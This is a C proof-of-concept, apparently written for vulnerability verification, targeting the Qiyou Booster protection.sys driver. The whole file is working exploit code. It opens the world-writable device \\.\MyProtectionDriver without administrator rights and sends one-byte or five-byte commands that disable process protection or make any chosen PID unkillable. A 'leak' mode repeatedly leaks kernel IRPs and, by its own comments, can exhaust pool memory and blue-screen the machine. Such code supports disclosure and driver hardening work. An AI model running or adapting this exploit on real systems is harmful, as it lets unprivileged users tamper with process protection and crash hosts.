// poc_qiyou_protection.c
// Local vulnerability verification tool for the Qiyou Booster protection.sys driver.
//
// Device: \\.\MyProtectionDriver (writable by Everyone; no administrator required)
// Commands: one byte 'd' = disable protection; five bytes 'e' + DWORD PID = protect the given process
//
// Build (x64):
//   x86_64-w64-mingw32-gcc -O2 -municode -o poc_qiyou_protection.exe poc_qiyou_protection.c -ladvapi32
//
// Usage:
//   poc_qiyou_protection.exe info              show device permissions
//   poc_qiyou_protection.exe protect <pid>     protect the given PID (the writer blocks afterwards; see below)
//   poc_qiyou_protection.exe unprotect         disable protection
//   poc_qiyou_protection.exe demo              full demo: protect -> cannot kill -> unprotect -> can kill
//   poc_qiyou_protection.exe victim            internal: a long-sleeping process
//   poc_qiyou_protection.exe leak <count>      internal: repeated writes to trigger kernel IRP leaks (DoS)
//
// IMPORTANT: the driver never calls IofCompleteRequest. Every write leaves the *writing process*
//            blocked in kernel mode (observed to exit by itself after about 10 minutes in our test).
//            Therefore protect/unprotect are executed in child processes.

#define _WIN32_WINNT 0x0600
#include <windows.h>
#include <aclapi.h>
#include <sddl.h>
#include <stdio.h>
#include <wchar.h>
#include <stdlib.h>

#define DEV_PATH L"\\\\.\\MyProtectionDriver"

static FILE *g_log;

// Wide-character output: the console path uses WriteConsoleW (independent of the CRT locale /
// code page), while redirected output and the log file use UTF-8. This avoids Chinese text being
// truncated to just the "[*]" prefix by vwprintf under the default locale.
static void logw(const wchar_t *fmt, ...)
{
    wchar_t wbuf[2048];
    va_list ap;
    va_start(ap, fmt);
    _vsnwprintf(wbuf, 2047, fmt, ap);
    wbuf[2047] = L'\0';
    va_end(ap);

    HANDLE hOut = GetStdHandle(STD_OUTPUT_HANDLE);
    DWORD mode = 0;
    if (hOut != INVALID_HANDLE_VALUE && GetConsoleMode(hOut, &mode)) {
        DWORD written = 0;
        WriteConsoleW(hOut, wbuf, (DWORD)wcslen(wbuf), &written, NULL);
    } else {
        char utf8[8192];
        int n = WideCharToMultiByte(CP_UTF8, 0, wbuf, -1, utf8, sizeof(utf8), NULL, NULL);
        if (n > 1) {
            fwrite(utf8, 1, (size_t)(n - 1), stdout);
            fflush(stdout);
        }
    }

    if (g_log) {
        char utf8[8192];
        int n = WideCharToMultiByte(CP_UTF8, 0, wbuf, -1, utf8, sizeof(utf8), NULL, NULL);
        if (n > 1) {
            fwrite(utf8, 1, (size_t)(n - 1), g_log);
            fflush(g_log);
        }
    }
}

static HANDLE open_device(DWORD access)
{
    return CreateFileW(DEV_PATH, access,
                       FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                       OPEN_EXISTING, 0, NULL);
}

static void print_sddl(HANDLE h)
{
    PSECURITY_DESCRIPTOR sd = NULL;
    if (GetSecurityInfo(h, SE_KERNEL_OBJECT,
                        OWNER_SECURITY_INFORMATION | GROUP_SECURITY_INFORMATION | DACL_SECURITY_INFORMATION,
                        NULL, NULL, NULL, NULL, &sd) == ERROR_SUCCESS) {
        LPWSTR s = NULL;
        if (ConvertSecurityDescriptorToStringSecurityDescriptorW(
                sd, SDDL_REVISION_1,
                OWNER_SECURITY_INFORMATION | GROUP_SECURITY_INFORMATION | DACL_SECURITY_INFORMATION,
                &s, NULL)) {
            logw(L"设备 SDDL: %ls\n", s);
            LocalFree(s);
        }
        LocalFree(sd);
    }
}

// Send a command. We intentionally do not call CloseHandle: the driver does not complete the
// CLOSE IRP, so closing the handle is very likely to block the current process.
static BOOL send_cmd(const void *buf, DWORD len)
{
    HANDLE h = open_device(GENERIC_READ | GENERIC_WRITE);
    if (h == INVALID_HANDLE_VALUE) {
        logw(L"[-] 打开设备失败: %lu\n", GetLastError());
        return FALSE;
    }
    DWORD wr = 0;
    BOOL ok = WriteFile(h, buf, len, &wr, NULL);
    logw(L"[%ls] WriteFile(%lu 字节) ok=%d err=%lu\n",
         ok ? L"+" : L"-", len, ok, ok ? 0 : GetLastError());
    return ok;
}

static int cmd_info(void)
{
    HANDLE h = open_device(GENERIC_READ | GENERIC_WRITE);
    logw(L"[*] CreateFileW(RW) = %p  err=%lu\n", h,
         h == INVALID_HANDLE_VALUE ? GetLastError() : 0);
    if (h == INVALID_HANDLE_VALUE)
        return 1;
    print_sddl(h);
    logw(L"[*] 本进程可读写该设备 —— 无需管理员权限\n");
    CloseHandle(h);
    return 0;
}

static int cmd_protect(DWORD pid)
{
    unsigned char buf[5];
    buf[0] = 'e';
    memcpy(buf + 1, &pid, 4);
    logw(L"[*] 发送保护命令: PID=%lu\n", pid);
    return send_cmd(buf, sizeof(buf)) ? 0 : 1;
}

static int cmd_unprotect(void)
{
    unsigned char c = 'd';
    logw(L"[*] 发送解除命令\n");
    return send_cmd(&c, 1) ? 0 : 1;
}

// Start a child process running the given command; the parent does not wait for it
// (the child blocks in kernel mode because of the leaked IRP).
static void spawn_self(const wchar_t *args, DWORD waitMs)
{
    wchar_t exe[MAX_PATH];
    GetModuleFileNameW(NULL, exe, MAX_PATH);
    wchar_t cmd[MAX_PATH * 2];
    _snwprintf(cmd, MAX_PATH * 2, L"\"%ls\" %ls", exe, args);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    if (CreateProcessW(NULL, cmd, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        if (waitMs)
            WaitForSingleObject(pi.hProcess, waitMs);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    } else {
        logw(L"[-] 启动子进程失败: %lu\n", GetLastError());
    }
}

static int cmd_demo(void)
{
    wchar_t exe[MAX_PATH];
    GetModuleFileNameW(NULL, exe, MAX_PATH);

    // 1. Start the victim process.
    wchar_t cmd[MAX_PATH * 2];
    _snwprintf(cmd, MAX_PATH * 2, L"\"%ls\" victim", exe);
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    if (!CreateProcessW(NULL, cmd, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        logw(L"[-] 起受害进程失败: %lu\n", GetLastError());
        return 1;
    }
    DWORD victim = pi.dwProcessId;
    CloseHandle(pi.hThread);
    logw(L"[*] 受害进程 PID = %lu\n", victim);
    Sleep(500);

    // 2. Protect it (in a child process, because the writer will block).
    wchar_t arg[MAX_PATH];
    _snwprintf(arg, MAX_PATH, L"protect %lu", victim);
    logw(L"[*] 保护受害进程...\n");
    spawn_self(arg, 1500);

    // 3. Try to terminate it.
    HANDLE h = OpenProcess(PROCESS_TERMINATE | PROCESS_QUERY_LIMITED_INFORMATION, FALSE, victim);
    logw(L"[*] OpenProcess(PROCESS_TERMINATE) = %p err=%lu\n", h, h ? 0 : GetLastError());
    if (h) {
        BOOL ok = TerminateProcess(h, 1);
        logw(L"[*] TerminateProcess 结果 ok=%d err=%lu  <- 期望被拒绝(5)\n",
             ok, ok ? 0 : GetLastError());
        CloseHandle(h);
    }

    // 4. Disable protection.
    logw(L"[*] 解除保护...\n");
    spawn_self(L"unprotect", 1500);

    // 5. Try again.
    h = OpenProcess(PROCESS_TERMINATE | PROCESS_QUERY_LIMITED_INFORMATION, FALSE, victim);
    logw(L"[*] 再次 OpenProcess = %p err=%lu\n", h, h ? 0 : GetLastError());
    if (h) {
        BOOL ok = TerminateProcess(h, 1);
        logw(L"[*] 再次 TerminateProcess ok=%d err=%lu  <- 期望成功\n",
             ok, ok ? 0 : GetLastError());
        CloseHandle(h);
    }

    // Cleanup.
    h = OpenProcess(PROCESS_TERMINATE, FALSE, victim);
    if (h) { TerminateProcess(h, 1); CloseHandle(h); }
    return 0;
}

// Demonstrate the kernel IRP leak: every open+write leaks one IRP; the handle is not closed.
static int cmd_leak(int count)
{
    logw(L"[!] 将写入 %d 次，每次泄漏一个内核 IRP，可能导致池耗尽/蓝屏\n", count);
    for (int i = 0; i < count; i++) {
        HANDLE h = open_device(GENERIC_READ | GENERIC_WRITE);
        if (h == INVALID_HANDLE_VALUE) {
            logw(L"[-] 第 %d 次打开失败: %lu\n", i, GetLastError());
            return 1;
        }
        unsigned char c = 'd';
        DWORD wr = 0;
        WriteFile(h, &c, 1, &wr, NULL);
        // Intentionally do not close the handle.
        if ((i + 1) % 1000 == 0)
            logw(L"[*] 已泄漏 %d 个 IRP\n", i + 1);
    }
    logw(L"[*] 完成\n");
    return 0;
}

int wmain(int argc, wchar_t **argv)
{
    // Append console output to poc_qiyou_protection.log next to the executable (UTF-8 with BOM).
    WCHAR logpath[MAX_PATH];
    GetModuleFileNameW(NULL, logpath, MAX_PATH);
    WCHAR *slash = wcsrchr(logpath, L'\\');
    if (slash) wcscpy(slash + 1, L"poc_qiyou_protection.log");
    else wcscpy(logpath, L"poc_qiyou_protection.log");
    BOOL is_new = (GetFileAttributesW(logpath) == INVALID_FILE_ATTRIBUTES);
    g_log = _wfopen(logpath, L"ab");
    if (g_log && is_new) {
        fwrite("\xEF\xBB\xBF", 1, 3, g_log);   // UTF-8 BOM
        fflush(g_log);
    }

    if (argc < 2) {
        logw(L"用法: poc_qiyou_protection.exe info|protect <pid>|unprotect|demo|victim|leak <n>\n");
        return 2;
    }

    if (!_wcsicmp(argv[1], L"info"))      return cmd_info();
    if (!_wcsicmp(argv[1], L"protect"))   return argc >= 3 ? cmd_protect((DWORD)_wtoi(argv[2])) : 2;
    if (!_wcsicmp(argv[1], L"unprotect")) return cmd_unprotect();
    if (!_wcsicmp(argv[1], L"demo"))      return cmd_demo();
    if (!_wcsicmp(argv[1], L"victim"))    { Sleep(120000); return 0; }
    if (!_wcsicmp(argv[1], L"leak"))      return argc >= 3 ? cmd_leak(_wtoi(argv[2])) : 2;

    logw(L"未知参数\n");
    return 2;
}
